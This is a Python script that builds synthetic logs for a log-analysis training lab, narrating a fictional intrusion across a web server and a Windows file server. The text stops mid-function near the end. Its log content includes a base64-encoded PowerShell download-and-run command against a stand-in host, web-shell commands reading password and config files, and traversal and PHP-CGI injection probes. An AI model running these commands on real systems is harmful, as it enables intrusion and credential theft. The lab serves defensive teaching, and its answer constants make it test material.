#!/usr/bin/env python3
"""Make files/ for the log analysis lab, the same bytes every time.

    python3 labs/log-analysis/build.py

One intrusion, written down by two machines in five files. Dunmarrow Cold Storage does not
exist, neither does anybody in these files, and every outside address comes from the three
blocks set aside for documentation.

    web/access.log            web01     nginx, combined format. Local time, offset printed
    linux/auth.log            web01     sshd, sudo and PAM. Classic stamps: no year, no zone
    linux/syslog              web01     cron, systemd and the firewall. The same clock
    windows/security.jsonl    DM-FS01   the Security log, one JSON event to a line. UTC
    windows/sysmon.jsonl      DM-FS01   the Sysmon log, the same way. UTC

web01 keeps US Eastern time, five hours behind UTC in January, and the evening it describes
runs past midnight UTC. That is deliberate: putting two machines on one clock is the lesson.

What happened is STORY below, and everything a task asks for is one of the constants above
it. The answers are in lab.yml, checks/timeline.sh and KEY.md as well. This prints them when
it runs; change one here and you change it there, and `sudo c3tctl lab prove log-analysis`
says so when the two disagree.

Nothing here is random in the sense of different next time. Every choice comes from Dice,
which is seeded and only ever asks the generator for its next float, so the evidence is the
same on whatever Python builds it.
"""
import base64
import datetime as dt
import hashlib
import json
from pathlib import Path
import random
import re

HERE = Path(__file__).resolve().parent
FILES = HERE / 'files'
UTC = dt.timezone.utc
EASTERN = dt.timezone(dt.timedelta(hours=-5))
MONTHS = ('Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec')
OPENS = dt.datetime(2027, 1, 8, 5, 0, 0, tzinfo=UTC)          # 00:00 Friday 8 January on web01
CLOSES = OPENS + dt.timedelta(hours=24)

# ---------------------------------------------------------------------------------------
# The cast. Two machines, and the handful of outside addresses that matter.
# ---------------------------------------------------------------------------------------
WEB, WEB_INSIDE, SITE = 'web01', '10.20.4.15', 'www.dunmarrow.example'
FS, FS_NAME, FS_INSIDE, DOMAIN = 'DM-FS01', 'DM-FS01.dunmarrow.example', '10.20.8.21', 'DUNMARROW'
DC, WSUS = '10.20.8.2', '10.20.8.5'
ADMIN_DESK, DEV_DESK, DEV_DESK_2, BUILD, MONITOR, HR_DESK = (
    '10.20.1.24', '10.20.1.52', '10.20.1.53', '10.20.1.40', '10.20.1.9', '10.20.2.21')

SPRAYER = '198.51.100.142'        # walks a list of names over ssh, gets one, is not seen again
OPERATOR = '203.0.113.97'         # the hands: the web shell, root's new key, the RDP logon
SCANNER = '192.0.2.219'           # the loudest address in the web log, and it never gets in
BRUTE = '192.0.2.166'             # many passwords at one account: a brute force, not a spray
CRAWLER = '198.51.100.201'
STAGER, STAGER_ADDRESS = 'cdn.printmon-updates.example', '192.0.2.80'
BEACON = ('198.51.100.61', 8443)
# Kept out of the evidence altogether, so the guide's examples can never be mistaken for it.
IN_THE_GUIDE = ('192.0.2.7', '192.0.2.44', '198.51.100.9', '203.0.113.5')

SHELL = '/uploads/careers/resume_2027.pdf.php'
SPRAYED = 'webdeploy'                                   # the Linux account the spray opened
BORROWED = 'svc-backup'                                 # the Windows account its file gave away
CREATED = 'svc_printmon'                                # the Windows account the attacker made
RUN_VALUE = 'SpoolerHealthCheck'
DROPPED = r'C:\ProgramData\PrintMon\spoolhc.exe'
PARENT = r'C:\Windows\System32\wsmprovhost.exe'
POWERSHELL = r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
URL = f'http://{STAGER}/hc/spoolhc.exe'
# What the encoded command says. It is text in a log and nothing else: no such host, no such
# file, and nothing in this lab ever runs it.
SCRIPT = ("$u='" + URL + "';$d='C:\\ProgramData\\PrintMon';"
          "New-Item -ItemType Directory -Force -Path $d|Out-Null;"
          "(New-Object Net.WebClient).DownloadFile($u,\"$d\\spoolhc.exe\");"
          "Start-Process \"$d\\spoolhc.exe\"")
ENCODED = base64.b64encode(SCRIPT.encode('utf-16-le')).decode()


def eastern(clock, day=8):
    """HH:MM:SS on web01's clock, as a moment."""
    hour, minute, second = clock.split(':')
    return (dt.datetime(2027, 1, day, int(hour), int(minute), tzinfo=EASTERN)
            + dt.timedelta(seconds=float(second)))


def zulu(clock, day=9):
    """HH:MM:SS in UTC, which is the clock DM-FS01 logs in."""
    hour, minute, second = clock.split(':')
    return (dt.datetime(2027, 1, day, int(hour), int(minute), tzinfo=UTC)
            + dt.timedelta(seconds=float(second)))


def after(moment, seconds):
    return moment + dt.timedelta(seconds=seconds)


# The intrusion, in the order it happened. The left column is what KEY.md calls each moment.
STORY = {
    'port scan':    eastern('20:41:07'),      # syslog: the firewall sees the operator first
    'first look':   eastern('20:44:02'),      # web: the operator reads the site
    'upload':       eastern('20:58:31'),      # web: the careers form takes a .php
    'shell':        eastern('20:59:12'),      # web: the first command          01:59:12Z
    'ssh':          eastern('21:47:13'),      # auth: one password accepted     02:47:13Z
    'knocking':     zulu('02:56:11.338'),     # security: 4625s from web01's address
    'credentials':  eastern('22:01:30'),      # auth: sudo cat of the backup job's password
    'lateral':      zulu('03:03:26.447'),     # security: 4624 type 3 over WinRM
    'powershell':   zulu('03:07:44.203'),     # security 4688, sysmon 1
    'account':      zulu('03:11:05.618'),     # security: 4720
    'run key':      zulu('03:13:02.377'),     # sysmon 13
    'key planted':  eastern('22:14:22'),      # auth: sudo tee -a authorized_keys
    'root':         eastern('22:16:05'),      # auth: root, by that key, from the operator
    'rdp':          zulu('03:18:37.094'),     # security: 4624 type 10 from the operator
    'cleanup':      eastern('22:41:50'),      # web: the shell deletes itself
}


class Dice:
    """Seeded choices that only ever ask for the next float.

    random.Random's helpers (choice, shuffle, randrange) have been reimplemented between
    Python releases; random() has not. Building everything on it is what lets a lab made on
    one machine be remade, byte for byte, on another.
    """

    def __init__(self, seed):
        self.source = random.Random(seed)

    def below(self, count):
        return int(self.source.random() * count)

    def between(self, low, high):
        return low + self.below(high - low + 1)

    def span(self, low, high):
        return low + self.source.random() * (high - low)

    def chance(self, odds):
        return self.source.random() < odds

    def pick(self, things):
        return things[self.below(len(things))]

    def weighted(self, things, weights):
        mark = self.source.random() * sum(weights)
        for thing, weight in zip(things, weights):
            mark -= weight
            if mark < 0:
                return thing
        return things[-1]

    def shuffled(self, things):
        things = list(things)
        for index in range(len(things) - 1, 0, -1):
            other = self.below(index + 1)
            things[index], things[other] = things[other], things[index]
        return things

    def hexes(self, count):
        return ''.join('0123456789abcdef'[self.below(16)] for _ in range(count))

    def guid(self):
        return '{%s-%s-%s-%s-%s}' % (self.hexes(8), self.hexes(4), self.hexes(4), self.hexes(4), self.hexes(12))

    def words(self, alphabet, count):
        return ''.join(alphabet[self.below(len(alphabet))] for _ in range(count))


def outside(dice):
    """Every documentation address nobody has a part for, in a fixed shuffled order."""
    named = {SPRAYER, OPERATOR, SCANNER, BRUTE, CRAWLER, STAGER_ADDRESS, BEACON[0], *IN_THE_GUIDE}
    endings = {address.rsplit('.', 1)[1] for address in named}
    every = [f'{block}.{host}' for block in ('192.0.2', '198.51.100', '203.0.113') for host in range(1, 255)
             if str(host) not in endings]
    return dice.shuffled(every)


# ---------------------------------------------------------------------------------------
# web/access.log
# ---------------------------------------------------------------------------------------
PAGES = (   # path, bytes, how often it is the page a visitor opens
    ('/', 8423, 30), ('/services/', 7388, 14), ('/services/blast-freezing/', 5961, 6),
    ('/services/cross-dock/', 5544, 5), ('/services/cold-chain-audit/', 6012, 3),
    ('/locations/', 4875, 9), ('/locations/harbor-road/', 4410, 4), ('/locations/mill-junction/', 4388, 3),
    ('/about/', 6120, 7), ('/careers/', 5230, 6), ('/contact/', 3982, 8), ('/news/', 6644, 5),
    ('/news/2026-12-new-dock-doors/', 5120, 2), ('/news/2027-01-holiday-hours/', 4012, 3),
    ('/portal/login.php', 2904, 4))
FURNITURE = (('/assets/css/site.css', 18244), ('/assets/js/site.js', 9120),
             ('/assets/img/logo.svg', 3312), ('/favicon.ico', 1150))
PICTURES = (('/assets/img/hero-dock.jpg', 148223), ('/assets/img/freezer-aisle.jpg', 96110),
            ('/assets/img/reefer-yard.jpg', 121874), ('/assets/img/team-harbor-road.jpg', 88402))
BROWSERS = (
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:146.0) Gecko/20100101 Firefox/146.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 '
    'Safari/537.36 Edg/143.0.0.0',
    'Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Linux; Android 15; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (Android 15; Mobile; rv:146.0) Gecko/146.0 Firefox/146.0')
ARRIVED_FROM = ('-', '-', '-', 'https://search.example/?q=cold+storage+harbor+road',
                'https://search.example/?q=dunmarrow+blast+freezing', 'https://directory.freight.example/cold-chain/',
                'https://search.example/?q=reefer+cross+dock+near+me')
HOUR_WEIGHTS = (2, 1, 1, 1, 1, 2, 5, 9, 13, 15, 15, 14, 12, 14, 14, 13, 11, 9, 7, 6, 5, 4, 3, 2)
OPERATOR_BROWSER = BROWSERS[3]
OPERATOR_TOOL = 'curl/8.14.1'
BOT_AGENTS = ('curl/7.88.1', 'python-requests/2.32.3', 'Go-http-client/1.1', '-', 'zgrab/0.x',
              'Mozilla/5.0 (compatible; masscan/1.3)', 'python-httpx/0.27.2', 'Wget/1.21.4')
BOT_PATHS = ('/.env', '/wp-login.php', '/xmlrpc.php', '/.git/config', '/admin/', '/phpmyadmin/', '/login',
             '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', '/shell.php', '/config.json',
             '/actuator/health', '/api/v1/status', '/.ssh/id_rsa', '/owa/', '/manager/html',
             '/boaform/admin/formLogin', '/cgi-bin/luci/', '/solr/admin/info/system', '/telescope/requests',
             '/server-status', '/wp-content/plugins/', '/_ignition/execute-solution', '/backup.zip')
PROBE_FOLDERS = ('', '/admin', '/administrator', '/backup', '/backups', '/cgi-bin', '/config', '/db', '/dev',
                 '/files', '/includes', '/old', '/portal', '/private', '/scripts', '/test', '/tmp', '/uploads',
                 '/web', '/wp-admin', '/wp-content')
PROBE_FILES = ('/', '/.env', '/.git/HEAD', '/.htaccess', '/.htpasswd', '/admin.php', '/backup.sql', '/backup.zip',
               '/config.php.bak', '/config.inc.php~', '/db.sql', '/dump.sql.gz', '/id_rsa', '/info.php',
               '/login.asp', '/phpinfo.php', '/server-status', '/shell.php', '/test.php', '/web.config',
               '/cmd.php?cmd=id')
PROBE_EXTRAS = ('/index.php?page=../../../../etc/passwd', '/cgi-bin/test.cgi', '/?-s', '/shell.php?cmd=id',
                '/c99.php', '/r57.php', '/uploads/shell.php?cmd=whoami', '/cmd.php?cmd=cat+/etc/passwd',
                '/uploads/cmd.php?cmd=id', '/careers/', '/careers/apply.php', '/robots.txt', '/sitemap.xml',
                '/portal/login.php', '/portal/config.php', '/portal/config.php.bak', '/portal/install.php',
                '/news/', '/services/', '/about/', '/contact/', '/locations/', '/icons/README',
                '/cgi-bin/php?-d+allow_url_include=on+-d+auto_prepend_file=php://input', '/.DS_Store',
                '/crossdomain.xml', '/phpMyAdmin/', '/webdav/', '/console/', '/jmx-console/')
REAL_PATHS = {path: size for path, size, _ in PAGES}
REAL_PATHS.update({'/robots.txt': 74, '/sitemap.xml': 2210})
# What came back through the shell, command by command. The sizes are what a small Linux
# box would answer; nothing was run to get them.
SHELL_COMMANDS = (
    ('20:59:12', 'id', 54), ('20:59:20', 'whoami', 9), ('20:59:31', 'uname+-a', 104),
    ('20:59:55', 'cat+/etc/passwd', 2194), ('21:00:40', 'ls+-la+/home', 368),
    ('21:01:12', 'cat+/etc/ssh/sshd_config', 3289), ('21:02:03', 'ls%20-la%20/var/www/html', 612),
    ('21:02:44', 'cat+/var/www/html/portal/config.php', 431), ('21:04:09', 'ss+-tlnp', 742),
    ('21:05:20', 'sudo+-n+-l', 0), ('21:06:25', 'ls+-la+/opt', 410),
    ('21:20:48', 'w', 187), ('22:20:16', 'w', 249), ('22:41:50', 'rm+-f+resume_2027.pdf.php', 0))


def web_stamp(moment):
    here = moment.astimezone(EASTERN)
    return f'{here.day:02d}/{MONTHS[here.month - 1]}/{here.year}:{here:%H:%M:%S} -0500'


def web_log(dice, pool):
    rows = []

    def hit(moment, address, method, path, status, size, came_from='-', agent='-', protocol='HTTP/1.1'):
        rows.append((moment, f'{address} - - [{web_stamp(moment)}] "{method} {path} {protocol}" '
                             f'{status} {size} "{came_from}" "{agent}"'))

    def modern(agent):
        return 'HTTP/2.0' if agent.startswith('Mozilla/5.0 (') and 'compatible' not in agent else 'HTTP/1.1'

    def dressed(moment, address, agent, page, first):
        """The files a browser asks for once it has the page."""
        here = f'https://{SITE}{page}'
        wanted = list(FURNITURE) if first else []
        if first or dice.chance(0.45):
            wanted.append(dice.pick(PICTURES))
        for path, size in wanted:
            moment = after(moment, dice.span(0.05, 0.6))
            hit(moment, address, 'GET', path, 200, size, here, agent, modern(agent))
        if not first and dice.chance(0.12):
            path, _ = dice.pick(FURNITURE[:2])
            hit(after(moment, 0.3), address, 'GET', path, 304, 0, here, agent, modern(agent))

    def visit(moment, address, agent, pages=None):
        came_from, first = dice.pick(ARRIVED_FROM), True
        for _ in range(pages or dice.weighted((1, 2, 3, 4, 5, 6), (30, 24, 18, 12, 9, 7))):
            path, size, _ = dice.weighted(PAGES, [weight for _, _, weight in PAGES])
            hit(moment, address, 'GET', path, 200, size, came_from, agent, modern(agent))
            dressed(moment, address, agent, path, first)
            came_from, first = f'https://{SITE}{path}', False
            moment = after(moment, dice.span(6, 95))
        return moment

    def in_hour():
        hour = dice.weighted(range(24), HOUR_WEIGHTS)
        return after(OPENS, hour * 3600 + dice.span(0, 3599))

    visitors, bots = pool[:330], pool[330:372]
    agents = {address: dice.pick(BROWSERS) for address in visitors}
    for _ in range(455):
        address = dice.pick(visitors)
        visit(in_hour(), address, agents[address])

    # Customers of the tracking portal: a login, a few lookups, a logout.
    for _ in range(16):
        address = dice.pick(visitors)
        agent, moment = agents[address], after(OPENS, dice.span(7.5, 18.5) * 3600)
        login = f'https://{SITE}/portal/login.php'
        hit(moment, address, 'GET', '/portal/login.php', 200, 2904, '-', agent, modern(agent))
        dressed(moment, address, agent, '/portal/login.php', True)
        moment = after(moment, dice.span(8, 30))
        if dice.chance(0.2):                           # a mistyped password: the form comes back
            hit(moment, address, 'POST', '/portal/login.php', 200, 2961, login, agent, modern(agent))
            moment = after(moment, dice.span(6, 20))
        hit(moment, address, 'POST', '/portal/login.php', 302, 0, login, agent, modern(agent))
        moment = after(moment, 0.4)
        hit(moment, address, 'GET', '/portal/dashboard.php', 200, 6100 + dice.between(0, 900), login, agent,
            modern(agent))
        for _ in range(dice.between(1, 5)):
            moment = after(moment, dice.span(9, 70))
            hit(moment, address, 'GET', f'/portal/track.php?id=DM-{dice.between(400000, 499999)}', 200,
                3300 + dice.between(0, 600), f'https://{SITE}/portal/dashboard.php', agent, modern(agent))
        hit(after(moment, dice.span(5, 40)), address, 'GET', '/portal/logout.php', 302, 0,
            f'https://{SITE}/portal/dashboard.php', agent, modern(agent))

    # Two people who applied for a job the way the form intends, and HR reading what they sent.
    for clock, address in (('09:41:17', visitors[3]), ('13:22:40', visitors[41])):
        agent, moment = agents[address], eastern(clock)
        hit(moment, address, 'GET', '/careers/', 200, 5230, 'https://search.example/?q=dunmarrow+jobs', agent,
            modern(agent))
        dressed(moment, address, agent, '/careers/', True)
        moment = after(moment, dice.span(20, 50))
        hit(moment, address, 'GET', '/careers/apply.php', 200, 3310, f'https://{SITE}/careers/', agent, modern(agent))
        moment = after(moment, dice.span(120, 260))
        hit(moment, address, 'POST', '/careers/apply.php', 200, 3402, f'https://{SITE}/careers/apply.php', agent,
            modern(agent))
    for clock, name, size in (('10:14:08', 'resume-dock-supervisor.pdf', 184220),
                              ('10:15:31', 'cv_reefer_technician.pdf', 96412),
                              ('15:40:52', 'application-forklift-operator.pdf', 241877)):
        hit(eastern(clock), HR_DESK, 'GET', f'/uploads/careers/{name}', 200, size, '-', BROWSERS[0], 'HTTP/2.0')

    # The monitor asks every five minutes whether the site is up. Only the scanner is louder,
    # and neither of them is the address that matters.
    for tick in range(288):
        hit(after(OPENS, tick * 300 + dice.span(0.2, 1.4)), MONITOR, 'GET', '/healthz', 200, 3, '-',
            'UptimeProbe/2.4 (+https://status.dunmarrow.example/)')

    # A search engine's crawler, twice.
    crawler = 'Mozilla/5.0 (compatible; IndexerBot/3.1; +http://crawler.search.example/bot.html)'
    for clock in ('02:10:44', '16:31:09'):
        moment = eastern(clock)
        for path in ['/robots.txt', '/sitemap.xml'] + [path for path, _, _ in dice.shuffled(PAGES)] * 2:
            hit(moment, CRAWLER, 'GET', path, 200, REAL_PATHS[path], '-', crawler)
            moment = after(moment, dice.span(18, 95))

    # The internet's background: a few requests each for things this site never had, and
    # nine clients that spoke TLS to a port that was not expecting it.
    for address in bots:
        agent, moment = dice.pick(BOT_AGENTS), after(OPENS, dice.span(0, 86000))
        for _ in range(dice.between(1, 6)):
            path = dice.pick(BOT_PATHS)
            method = dice.weighted(('GET', 'POST', 'HEAD'), (16, 3, 1))
            hit(moment, address, method, path, 403 if path.startswith('/.') else 404,
                0 if method == 'HEAD' else 162, '-', agent)          # a HEAD is answered with no body
            moment = after(moment, dice.span(0.4, 9))
    for address in bots[:9]:
        moment = after(OPENS, dice.span(0, 86000))
        rows.append((moment, f'{address} - - [{web_stamp(moment)}] '
                             '"\\x16\\x03\\x01\\x00\\xEE\\x01\\x00\\x00\\xEA\\x03\\x03" 400 166 "-" "-"'))

    # The scanner: seven and a half minutes, more requests than anybody, and nothing to show.
    probes = [folder + name for folder in PROBE_FOLDERS for name in PROBE_FILES]
    probes = dice.shuffled(probes)[:402] + list(PROBE_EXTRAS)
    probes = ['/'] + dice.shuffled(probes)
    moment = eastern('14:12:03')
    for number, path in enumerate(probes):
        bare = path.split('?')[0]
        if bare in REAL_PATHS:
            status, size = 200, REAL_PATHS[bare]
        elif '/.' in path or bare in ('/uploads/', '/includes/', '/private/'):
            status, size = 403, 162
        elif bare == '/portal/':
            status, size = 302, 0
        else:
            status, size = 404, 162
        hit(moment, SCANNER, 'GET', path, status, size, '-',
            f'Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:{number * 7 + 1:06d})')
        moment = after(moment, dice.span(0.6, 1.5))

    # The operator. First a look round with a browser, then the form, then the shell.
    look, here = STORY['first look'], f'https://{SITE}'
    for gap, method, path, status, size, came_from in (
            (0, 'GET', '/', 200, 8423, '-'),
            (18, 'GET', '/careers/', 200, 5230, here + '/'),
            (39, 'GET', '/careers/apply.php', 200, 3310, here + '/careers/'),
            (88, 'GET', '/robots.txt', 200, 74, '-'),
            (131, 'GET', '/portal/login.php', 200, 2904, here + '/'),
            (149, 'POST', '/portal/login.php', 200, 2961, here + '/portal/login.php'),
            (158, 'POST', '/portal/login.php', 200, 2961, here + '/portal/login.php'),
            (171, 'POST', '/portal/login.php', 200, 2961, here + '/portal/login.php'),
            (236, 'GET', '/uploads/', 403, 162, '-'),
            (251, 'GET', '/uploads/careers/', 403, 162, '-'),
            (826, 'POST', '/careers/apply.php', 200, 3402, here + '/careers/apply.php'),
            (840, 'GET', '/uploads/careers/resume_2027.pdf', 200, 31544, '-')):
        hit(after(look, gap), OPERATOR, method, path, status, size, came_from, OPERATOR_BROWSER, 'HTTP/2.0')
        if path in ('/', '/careers/', '/portal/login.php') and method == 'GET':
            dressed(after(look, gap), OPERATOR, OPERATOR_BROWSER, path, path == '/')
    hit(STORY['upload'], OPERATOR, 'POST', '/careers/apply.php', 200, 3402, here + '/careers/apply.php',
        OPERATOR_BROWSER, 'HTTP/2.0')
    assert eastern(SHELL_COMMANDS[0][0]) == STORY['shell'] and eastern(SHELL_COMMANDS[-1][0]) == STORY['cleanup']
    for clock, command, size in SHELL_COMMANDS:
        hit(eastern(clock), OPERATOR, 'GET', f'{SHELL}?cmd={command}', 200, size, '-', OPERATOR_TOOL)
    hit(after(STORY['cleanup'], 8), OPERATOR, 'GET', f'{SHELL}?cmd=id', 404, 162, '-', OPERATOR_TOOL)

    rows.sort(key=lambda row: row[0])
    return [text for _, text in rows]


# ---------------------------------------------------------------------------------------
# linux/auth.log and linux/syslog
# ---------------------------------------------------------------------------------------
# Who has an account on web01, which is what decides whether sshd says "invalid user".
ON_WEB01 = {'root': 0, 'tbrandt': 1001, 'mokafor': 1002, 'lvance': 1003, SPRAYED: 1004,
            'backup': 34, 'ansible': 1005}
# The list the sprayer walks: the names the shell read out of /etc/passwd, and the names on
# the company's staff page made into logins the same way.
SPRAY_LIST = ('root', 'tbrandt', 'mokafor', 'lvance', SPRAYED, 'backup', 'ansible',
              'rdelgado', 'kpetrov', 'ahale', 'jwhitlock', 'nsorensen', 'cfairbanks', 'dmbeki',
              'ecastellan', 'poyelaran', 'svantongeren', 'hiwasaki', 'gthornbury', 'bachterberg',
              'admin', 'deploy', 'jenkins', 'git', 'postgres', 'svc-backup')
NOISE_NAMES = ('root', 'root', 'root', 'admin', 'ubuntu', 'user', 'test', 'oracle', 'postgres', 'git', 'pi',
               'ftpuser', 'guest', 'deploy', 'hadoop', 'es', 'minecraft', 'support', 'ubnt', 'debian', 'www',
               'nagios', 'tomcat', 'steam', 'vagrant')
OLD_OFFER = ('diffie-hellman-group14-sha1,diffie-hellman-group-exchange-sha1,diffie-hellman-group1-sha1')


def syslog_stamp(moment):
    here = moment.astimezone(EASTERN)
    return f'{MONTHS[here.month - 1]} {here.day:>2} {here:%H:%M:%S}'


def linux_logs(dice, pool):
    auth, system, jobs = [], [], []
    session = [387]
    fingerprints = {}

    def to_auth(moment, text):
        auth.append((moment, text))

    def to_syslog(moment, text):
        system.append((moment, text))

    def job(moment, emit):
        """One process. Its pid is handed out later, in the order they started."""
        jobs.append((moment, len(jobs), emit))

    def fingerprint(owner):
        if owner not in fingerprints:
            fingerprints[owner] = 'SHA256:' + dice.words(
                'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/', 43)
        return fingerprints[owner]

    def knock(moment, address, name, tries=1):
        """One connection that tries a password and does not get in."""
        port, known = dice.between(32768, 60999), name in ON_WEB01
        think, linger = dice.span(1.6, 2.9), dice.span(0.1, 0.9)
        polite = dice.chance(0.3)

        def emit(pid):
            tag, when = f'sshd[{pid}]: ', moment
            if not known:
                to_auth(when, tag + f'Invalid user {name} from {address} port {port}')
                when = after(when, think)
                to_auth(when, tag + 'pam_unix(sshd:auth): check pass; user unknown')
                to_auth(when, tag + 'pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 '
                                    f'tty=ssh ruser= rhost={address} ')
            else:
                when = after(when, think)
                to_auth(when, tag + 'pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 '
                                    f'tty=ssh ruser= rhost={address}  user={name}')
            who = name if known else f'invalid user {name}'
            failed = f'Failed password for {who} from {address} port {port} ssh2'
            when = after(when, think)
            to_auth(when, tag + failed)
            if tries > 1:
                # rsyslog folds a run of identical lines into one. Six tries are two lines.
                when = after(when, think * (tries - 1))
                to_auth(when, tag + f'message repeated {tries - 1} times: [ {failed}]')
            when = after(when, linger)
            state = 'authenticating' if known else 'invalid'
            if tries >= 6:
                to_auth(when, tag + f'error: maximum authentication attempts exceeded for {who} from '
                                    f'{address} port {port} ssh2 [preauth]')
                to_auth(when, tag + f'Disconnecting {state} user {name} {address} port {port}: '
                                    'Too many authentication failures [preauth]')
            elif polite:
                to_auth(when, tag + f'Received disconnect from {address} port {port}:11: Bye Bye [preauth]')
                to_auth(when, tag + f'Disconnected from {state} user {name} {address} port {port} [preauth]')
            else:
                to_auth(when, tag + f'Connection closed by {state} user {name} {address} port {port} [preauth]')
            if tries > 1:
                to_auth(when, tag + f'PAM {tries - 1} more authentication failure{"s" if tries > 2 else ""}; '
                                    f'logname= uid=0 euid=0 tty=ssh ruser= rhost={address} '
                                    + (f' user={name}' if known else ''))
            if tries > 3:
                to_auth(when, tag + f'PAM service(sshd) ignoring max retries; {tries} > 3')
        job(moment, emit)

    def stray(moment, address):
        """A connection that never gets as far as a password."""
        port, kind = dice.between(32768, 60999), dice.below(4)

        def emit(pid):
            tag = f'sshd[{pid}]: '
            if kind == 0:
                to_auth(after(moment, 0.4), tag + f'Connection closed by {address} port {port} [preauth]')
            elif kind == 1:
                to_auth(after(moment, 0.2),
                        tag + f'banner exchange: Connection from {address} port {port}: invalid format')
            elif kind == 2:
                to_auth(after(moment, 0.3), tag + f'Unable to negotiate with {address} port {port}: no matching key '
                                                  f'exchange method found. Their offer: {OLD_OFFER} [preauth]')
            else:
                to_auth(after(moment, 0.5), tag + f'Connection reset by {address} port {port} [preauth]')
        job(moment, emit)

    def logged_in(arrives, leaves, address, name, how, sudo=(), terminal='pts/0', mistyped=False):
        """A logon that works, what it ran with sudo, and the logoff."""
        port, uid = dice.between(32768, 60999), ON_WEB01[name]
        if mistyped:
            knock(after(arrives, -14), address, name)

        def emit(pid):
            tag, child = f'sshd[{pid}]: ', f'sshd[{pid + 2}]: '
            session[0] += 1
            number = session[0]
            proof = f': ED25519 {fingerprint(name + address)}' if how == 'publickey' else ''
            to_auth(arrives, tag + f'Accepted {how} for {name} from {address} port {port} ssh2{proof}')
            to_auth(arrives, tag + f'pam_unix(sshd:session): session opened for user {name}(uid={uid}) by (uid=0)')
            to_auth(arrives, f'systemd-logind[603]: New session {number} of user {name}.')
            to_syslog(arrives, f'systemd[1]: Started Session {number} of User {name}.')
            for moment, command, folder in sudo:
                where = f'TTY={terminal} ; PWD={folder or ("/root" if name == "root" else "/home/" + name)}'
                to_auth(moment, f'sudo: {name:>8} : {where} ; USER=root ; COMMAND={command}')
                if command != 'list':
                    to_auth(moment, f'sudo: pam_unix(sudo:session): session opened for user root(uid=0) by '
                                    f'{name}(uid={uid})')
                    to_auth(after(moment, dice.span(0.02, 1.6)),
                            'sudo: pam_unix(sudo:session): session closed for user root')
                if 'reload nginx' in command:
                    nginx = 'A high performance web server and a reverse proxy server'
                    to_syslog(after(moment, 0.1), f'systemd[1]: Reloading {nginx}...')
                    to_syslog(after(moment, 0.3), f'systemd[1]: Reloaded {nginx}.')
                if 'reload php' in command:
                    to_syslog(after(moment, 0.1), 'systemd[1]: Reloading The PHP 8.1 FastCGI Process Manager...')
                    to_syslog(after(moment, 0.4), 'systemd[1]: Reloaded The PHP 8.1 FastCGI Process Manager.')
            to_auth(leaves, child + f'Received disconnect from {address} port {port}:11: disconnected by user')
            to_auth(leaves, child + f'Disconnected from user {name} {address} port {port}')
            to_auth(leaves, tag + f'pam_unix(sshd:session): session closed for user {name}')
            to_auth(leaves, f'systemd-logind[603]: Session {number} logged out. Waiting for processes to exit.')
            to_auth(after(leaves, 0.1), f'systemd-logind[603]: Removed session {number}.')
            to_syslog(after(leaves, 0.1), f'systemd[1]: session-{number}.scope: Deactivated successfully.')
        job(arrives, emit)

    def cron(moment, owner, command):
        uid = ON_WEB01.get(owner, 33)

        def emit(pid):
            opened = f'session opened for user {owner}(uid={uid}) by (uid=0)'
            to_auth(moment, f'CRON[{pid}]: pam_unix(cron:session): {opened}')
            to_syslog(moment, f'CRON[{pid + 1}]: ({owner}) CMD ({command})')
            to_auth(after(moment, dice.span(0.02, 2.4)),
                    f'CRON[{pid}]: pam_unix(cron:session): session closed for user {owner}')
        job(moment, emit)

    def unit(moment, name, long=1.0, service=None):
        to_syslog(moment, f'systemd[1]: Starting {name}...')
        if service:
            to_syslog(after(moment, long), f'systemd[1]: {service}: Deactivated successfully.')
        to_syslog(after(moment, long), f'systemd[1]: Finished {name}.')

    # --- the machine's own day -------------------------------------------------------
    for hour in range(24):
        cron(after(OPENS, hour * 3600 + 17 * 60 + 1), 'root', '   cd / && run-parts --report /etc/cron.hourly')
        for minute in (9, 39):
            cron(after(OPENS, hour * 3600 + minute * 60 + 1), 'root',
                 '  [ -x /usr/lib/php/sessionclean ] && if [ ! -d /run/systemd/system ]; then '
                 '/usr/lib/php/sessionclean; fi')
            unit(after(OPENS, hour * 3600 + minute * 60 + dice.span(1, 40)), 'Clean php session files',
                 dice.span(0.1, 0.5), 'phpsessionclean.service')
    cron(eastern('01:30:01'), 'root', '/opt/backup/bin/push-backup.sh')
    cron(eastern('06:25:01'), 'root', 'test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )')
    unit(eastern('00:00:03'), 'Rotate log files', 0.8, 'logrotate.service')
    unit(eastern('00:00:03'), 'Daily man-db regeneration', 0.3, 'man-db.service')
    unit(eastern('03:10:38'), 'Certbot', 1.9, 'certbot.service')
    unit(eastern('15:10:38'), 'Certbot', 2.1, 'certbot.service')
    unit(eastern('06:11:20'), 'Daily apt download activities', 4.2, 'apt-daily.service')
    unit(eastern('06:41:52'), 'Daily apt upgrade and clean activities', 2.7, 'apt-daily-upgrade.service')
    unit(eastern('04:05:44'), 'Message of the Day', 0.2, 'motd-news.service')
    unit(eastern('16:05:44'), 'Message of the Day', 0.2, 'motd-news.service')
    unit(eastern('11:42:15'), 'Cleanup of Temporary Directories', 0.1, 'systemd-tmpfiles-clean.service')
    unit(eastern('00:41:09'), 'Discard unused blocks on filesystems from /etc/fstab', 1.4, 'fstrim.service')

    # --- the people who work here ---------------------------------------------------------
    logged_in(eastern('08:41:10'), eastern('09:26:44'), ADMIN_DESK, 'tbrandt', 'publickey', sudo=(
